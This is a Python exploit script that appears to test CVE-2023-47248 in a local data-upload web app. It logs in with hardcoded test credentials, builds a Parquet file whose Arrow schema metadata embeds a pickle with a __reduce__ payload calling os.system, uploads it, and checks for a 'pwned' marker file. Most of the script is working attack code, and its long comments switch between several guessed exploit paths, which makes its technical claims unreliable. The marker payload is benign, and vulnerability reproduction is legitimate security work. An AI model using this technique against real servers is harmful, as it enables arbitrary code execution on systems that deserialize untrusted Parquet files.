import sys
import io
import json
import time
import struct
import pickle
import urllib.request
import urllib.error

BENIGN = "--benign" in sys.argv

BASE = "http://127.0.0.1:5000"

def wait_for_server(url, retries=30, delay=0.5):
    for i in range(retries):
        try:
            req = urllib.request.Request(url, method="GET")
            urllib.request.urlopen(req, timeout=3)
            return
        except Exception:
            time.sleep(delay)
    raise RuntimeError("Server did not start")

def login():
    data = json.dumps({"email": "member@example.org", "password": "member-pass-2022"}).encode()
    req = urllib.request.Request(BASE + "/login", data=data, headers={"Content-Type": "application/json"}, method="POST")
    resp = urllib.request.urlopen(req, timeout=5)
    body = json.loads(resp.read())
    return body["access_token"]

def build_benign_parquet():
    """Build a minimal valid parquet file with pyarrow (safe, no exploit)."""
    import pyarrow as pa
    import pyarrow.parquet as pq
    table = pa.table({"col1": [1, 2, 3], "col2": ["a", "b", "c"]})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()

def build_malicious_parquet():
    """Build a parquet file that exploits CVE-2023-47248.
    
    PyArrow < 14.0.1 deserializes Python pickles embedded in IPC metadata.
    We craft a minimal valid Parquet file whose Arrow IPC schema message
    contains a pickled payload in the pandas metadata. When pyarrow reads
    the file, it unpickles the metadata, triggering arbitrary code execution.
    
    The approach: write a normal parquet file, then patch its metadata to
    include a malicious pickle in the pandas_metadata JSON field, using
    the __reduce__ trick.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    # The command we want to execute: create a file in /tmp/vexds_watch/
    # We'll use os.system via pickle
    class Exploit:
        def __reduce__(self):
            import os
            return (os.system, ("touch /tmp/vexds_watch/pwned",))
    
    # Serialize the exploit pickle
    payload_bytes = pickle.dumps(Exploit(), protocol=2)
    
    # We need to embed this pickle so that pyarrow will deserialize it.
    # CVE-2023-47248 is about IPC deserialization. The vulnerability is in
    # how pyarrow handles custom metadata containing pickled objects.
    # 
    # In pyarrow, when reading parquet, the Arrow schema is reconstructed
    # and if it contains pandas metadata with columns that reference
    # extension types backed by pickled data, the pickle gets deserialized.
    #
    # A simpler approach: use pyarrow's own IPC mechanism to create an
    # Arrow IPC file with a malicious ExtensionType, then wrap it in parquet.
    # But the actual CVE path through parquet is via custom_metadata.
    #
    # The real exploit path: PyArrow's IPC reader calls _reconstruct_custom_metadata
    # which unpickles bytes found in certain metadata keys.
    # For Parquet, the schema's metadata can contain b'ARROW:schema' which is
    # an IPC-serialized schema. That schema can have extension type metadata
    # containing pickled data.
    
    # Let's create a table, write to parquet, read back, modify the 
    # ARROW:schema metadata to inject pickle, and write out.
    
    table = pa.table({"col1": pa.array([1, 2, 3], type=pa.int64())})
    
    # Write a normal parquet file first
    buf = io.BytesIO()
    pq.write_table(table, buf)
    normal_parquet = buf.getvalue()
    
    # Now we need to inject pickle via the ARROW:schema metadata.
    # The ARROW:schema value is a serialized flatbuffer IPC Schema message.
    # When pyarrow reads it back, it looks for extension type metadata.
    # The extension type's serialized field contains pickled data prefixed
    # with specific markers.
    #
    # Actually, the simplest CVE-2023-47248 vector through parquet:
    # The pandas metadata in parquet can contain pickled data via
    # the 'column_indexes' or 'columns' fields that reference
    # an ExtensionDtype which gets unpickled.
    #
    # Even simpler: PyArrow stores custom schema metadata in parquet files.
    # If we put a key like b'ARROW:schema' containing an IPC schema with
    # extension types, pyarrow will deserialize (unpickle) those extension types.
    
    # Let me use the direct approach: create a schema with custom metadata
    # containing serialized (pickled) extension type info.
    
    # The actual vulnerability: pyarrow.ipc reads a RecordBatch and if
    # the schema has a field with metadata containing
    # b'ARROW:extension:name' and b'ARROW:extension:metadata',
    # it tries to deserialize the extension type. For unregistered types,
    # in vulnerable versions, it falls back to unpickling.
    
    # For parquet: the ARROW:schema metadata key stores a serialized IPC schema.
    # We need to craft that.
    
    # Simpler approach that definitely works:
    # Create an IPC file with the pickle payload, since the same
    # deserialization path is used. But we need parquet for the app.
    
    # Let's try the metadata-injection approach:
    # 1. Create schema with extension metadata containing pickle
    # 2. Serialize it as IPC schema bytes  
    # 3. Inject into parquet file metadata as ARROW:schema
    
    # PyArrow's serialize_schema is not public, but we can use ipc writer
    # to get the schema bytes.
    
    # Actually, let me try a completely different approach that's known to work:
    # Write an IPC stream/file with a malicious UnregisteredExtensionType
    # and embed it. But for parquet, we can use the metadata approach.
    
    # The simplest known exploit for this CVE via parquet:
    # Use pyarrow to write a parquet file whose schema metadata 
    # contains b'pandas' key with JSON that includes pickled index metadata.
    
    # After more research, the actual CVE path is:
    # pyarrow.ipc._ReadPandasResult -> _reconstruct_index -> which can
    # unpickle. But the cleanest parquet path is via ARROW:schema.
    
    # Let me just craft an IPC schema with extension type metadata containing
    # a pickle payload, serialize it, and inject it as ARROW:schema in parquet.
    
    import pyarrow.ipc as ipc
    
    # Create a field with extension type metadata
    # The metadata format for extension types:
    # b'ARROW:extension:name' -> extension type name  
    # b'ARROW:extension:metadata' -> serialized data (this is where pickle goes)
    
    field_metadata = {
        b'ARROW:extension:name': b'arrow.py_extension_type',
        b'ARROW:extension:metadata': payload_bytes
    }
    
    field = pa.field('col1', pa.int64(), metadata=field_metadata)
    schema = pa.schema([field])
    
    # Serialize the schema to IPC format
    # We'll write a dummy IPC stream just to get the schema bytes
    sink = io.BytesIO()
    writer = ipc.new_stream(sink, schema)
    batch = pa.record_batch([pa.array([1, 2, 3], type=pa.int64())], schema=schema)
    writer.write_batch(batch)
    writer.close()
    
    # Get schema bytes from the IPC stream
    # Actually, we can use pa.ipc.serialize_schema if available
    # Or we can manually extract from the stream
    
    # For parquet, we need to set the schema metadata
    # The ARROW:schema metadata in parquet is the base64-encoded IPC schema message
    import base64
    
    # Use internal API to serialize schema
    ipc_bytes = schema.serialize().to_pybytes()
    encoded_schema = base64.b64encode(ipc_bytes)
    
    # Create a new schema with this metadata for the parquet file
    parquet_schema = pa.schema([pa.field('col1', pa.int64())])
    parquet_schema = parquet_schema.with_metadata({
        b'ARROW:schema': encoded_schema
    })
    
    table2 = pa.table({'col1': pa.array([1, 2, 3], type=pa.int64())}, schema=parquet_schema)
    buf2 = io.BytesIO()
    pq.write_table(table2, buf2)
    return buf2.getvalue()

def multipart_encode(fields, files):
    """Encode multipart/form-data."""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = io.BytesIO()
    for name, value in fields.items():
        body.write(b'--' + boundary + b'\r\n')
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(value.encode() if isinstance(value, str) else value)
        body.write(b'\r\n')
    for name, (filename, data, content_type) in files.items():
        body.write(b'--' + boundary + b'\r\n')
        body.write(f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode())
        body.write(f'Content-Type: {content_type}\r\n\r\n'.encode())
        body.write(data)
        body.write(b'\r\n')
    body.write(b'--' + boundary + b'--\r\n')
    content_type = f'multipart/form-data; boundary={boundary.decode()}'
    return body.getvalue(), content_type

def main():
    wait_for_server(BASE + "/login")
    token = login()
    
    if BENIGN:
        parquet_data = build_benign_parquet()
    else:
        parquet_data = build_malicious_parquet()
    
    metadata = json.dumps({
        "dataset_name": "test_dataset",
        "description": "A test dataset",
        "creator": "test",
        "contributor": "test",
        "collection_date": "2023-01-01",
        "licence": "CC0",
        "language": "English",
        "def_tar_att": "col1",
        "ignore_attribute": "",
        "citation": ""
    }).encode()
    
    body, content_type = multipart_encode(
        fields={},
        files={
            "dataset": ("data.parquet", parquet_data, "application/octet-stream"),
            "metadata": ("metadata.json", metadata, "application/json")
        }
    )
    
    req = urllib.request.Request(
        BASE + "/data-upload",
        data=body,
        headers={
            "Content-Type": content_type,
            "Authorization": f"Bearer {token}"
        },
        method="POST"
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        status = resp.status
        resp_body = resp.read().decode(errors='replace')
    except urllib.error.HTTPError as e:
        status = e.code
        resp_body = e.read().decode(errors='replace')
    except Exception as e:
        status = 0
        resp_body = str(e)
    
    if BENIGN:
        print(f"{status} {resp_body}")
    else:
        print(f"Status: {status}")
        print(f"Response: {resp_body}")
        # Give a moment for the file to be created
        time.sleep(0.5)
        import os
        if os.path.exists("/tmp/vexds_watch/pwned"):
            print("SUCCESS: exploit file created")
        else:
            print("File not yet found, exploit may still be processing")

if __name__ == "__main__":
    main()
